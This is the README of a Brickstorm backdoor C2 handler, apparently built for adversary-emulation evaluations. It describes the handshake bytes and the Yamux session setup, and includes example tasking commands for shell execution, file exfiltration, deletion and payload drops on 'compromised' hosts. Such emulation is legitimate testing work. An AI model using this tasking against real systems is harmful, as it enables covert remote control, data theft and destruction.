# Brickstorm HTTP/Websocket Handler

The Brickstorm HTTPS/Websocket Handler functions as the server-side counterpart to the Brickstorm backdoor, and communicates with it over WSS. 

## Components

The handler consists of an HTTP/S listener that listens on a specified address/port for websocket requests.

All initial requests must contain the following headers:
- `Authorization`: Field should contain the backdoor's unique identifier.

After the websocket connection is created, the C2 and backdoor will perform a manual handshake. The Brickstorm backdoor will send a hard-coded string authentication key to the handler, once
the key is verified the handler will respond with the following acknowledgement message: `{0xDF, 0xCC, 0xFE}` to which the backdoor responds with: `{0xFE, 0xCC, 0xCC}`. If the authentication key or any
acknowledgement messages do not match the expected, the connection will be closed and reattempted.

Once the manual handshake is completed successfully, the Brickstorm backdoor multiplexes the connection to abstract new C2 sessions. This is done using [HashiCorp's Yamux library](https://github.com/hashicorp/yamux). The backdoor acts as the listening server, and the Brickstorm handler will act as the client.

## Encryption
Currently not implemented.

## Usage

### Building

To build the control server binary, run the following command from the `evalsC2server` directory:

```
go build -o controlServer main.go
```

### Configuration

To enable and configure the Brickstorm handler within the control server, provide an `brickstorm` entry in your handler configuration YAML file (see example below). Adjust the host and port values as necessary.

HTTP Example:

```
brickstorm:
  host: 10.100.0.70
  port: 80
  https: false
  enabled: true
```

HTTPS Example:

```
brickstorm:
  host: 10.100.0.70
  port: 80
  https: true
  cert_file: "path/to/cert_file"
  key_file: "path/to/key_file"
  enabled: true
```

Run the `controlServer` binary as `sudo` and monitor the output to see Brickstorm handler updates. Ex:

```
sudo ./controlServer -c ./config/your_handler_config.yml
```

### Testing

Unit tests for the Brickstorm handler are available in the `brickstorm_test.go` file. To run these tests, run the following command from the `evalsC2server` directory:

```
sudo go test ./...
```

To run only a single test, navigate to the `evalsC2server\handlers\brickstorm` directory and run:

```
sudo go test -run NameOfTestFunction
```

### Tasking
To submit a task to the C2 server, pass the task information to the REST API server in a JSON dictionary string containing the following fields:

| Field | Data Type | Necessity | Description |
| ------------ | ----------- | ----------- |----------- |
| id | int | required | The command ID of the task the implant will execute. A table detailing the different tasks is available below. |
| endpoint | string | optional | Web server endpoint, required if sending web server tasks. A table detailing the different endpoints is below. |
| filepath | string | optional | Relevant filepath for web server requests. Required if sending web server request. |
| args | string | optional | Command line arguments for the implant to execute. Required if sending cmd exec task. |
| append | string | optional | A string indicating "yes" or "no" for appending the file for file download tasks. If not provided, default value will be "no". |
| payload | string | optional | Name of the file to download. Required if sending file download task. |
| offset | int | optional | Offset of requested file for file upload tasks. If not provided, default value will be 0. |

The following table contains the various acceptable commands and their meanings:

| Command ID | Arguments | Implant Output | Description |
| ---------- | --------- | -------------- | ------------|
| 92 | File path, payload name, append, offset | "ok" or success/error message | Web server request |
| 15 | CLI arguments | Process output of CLI args | Command execution using /bin/sh |
| 20 | CLI arguments | Process output of CLI args | Command execution using os/exec |
| 100 | None | None | Heartbeat |

The following table contains the various web server endpoints:

| Endpoint | Arguments | Description |
| -------- | ------------ | ----------- |
| list-dir | File path | List the contents of a directory on the compromised system. |
| get-file | File path, offset | Exfils a file from the compromised system at requested offset (default is 0). |
| delete-dir | File path | Delete a directory on the compromised system. |
| delete-file | File path | Delete a file on the compromised system. |
| mkdir | File path | Create a directory on the compromised system. |
| put-file | File path, append, payload name | Downloads a file onto the compromised system. |

Use the following format to submit the commands from the `evalsC2server` directory:

```
./evalsC2client.py --set-task <Session ID> '{"id":<id>, "endpoint":"<endpoint>", "filepath":"<file path>", "args":"<CLI args>", "append":"<yes/no>", "payload":"<payload name>", "offset":<offset>}'
```

Example commands:

- Web server `put-file`: File download of payload `examplepayload.txt` and append to existing file

  ```
  ./evalsC2client.py --set-task <Session ID> '{"id": 92, "endpoint": "put-file", "filepath": "/path/on/comprimised/host/examplepayload.txt", "payload": "examplepayload.txt", "append": "yes"}'
  ```

- Shell command exec: Task command execution of `whoami`

  ```
  ./evalsC2client.py --set-task <Session ID> '{"id": 15, "args": "whoami"}'
  ```

- Process command exec: Task command execution of `whoami`

  ```
  ./evalsC2client.py --set-task <Session ID> '{"id": 20, "args": "whoami"}'
  ```

- Web server `get-file`: File upload of payload at path `/path/to/examplepayload.txt` and offset 10 on victim host

  ```
  ./evalsC2client.py --set-task <Session ID> '{"id": 92, "endpoint": "get-file", "filepath": "/path/to/examplepayload.txt", "offset": 10}'
  ```

- Web server `mkdir`: Make directory `testdir` on victim host

  ```
  ./evalsC2client.py --set-task <Session ID> '{"id": 92, "endpoint": "mkdir", "filepath": "/path/to/testdir"}'
  ```

## CTI References
1. https://cloud.google.com/blog/topics/threat-intelligence/brickstorm-espionage-campaign
2. https://cloud.google.com/blog/topics/threat-intelligence/ivanti-post-exploitation-lateral-movement
3. https://www.crowdstrike.com/en-us/blog/warp-panda-cloud-threats/
4. https://www.picussecurity.com/resource/blog/brickstorm-malware-unc5221-targets-tech-and-legal-sectors-in-the-united-states
5. https://blog.nviso.eu/wp-content/uploads/2025/04/NVISO-BRICKSTORM-Report.pdf
6. https://www.cisa.gov/news-events/analysis-reports/ar25-338a
7. https://www.resecurity.com/blog/article/f5-big-ip-source-code-leak-tied-to-state-linked-campaigns-using-brickstorm-backdoor

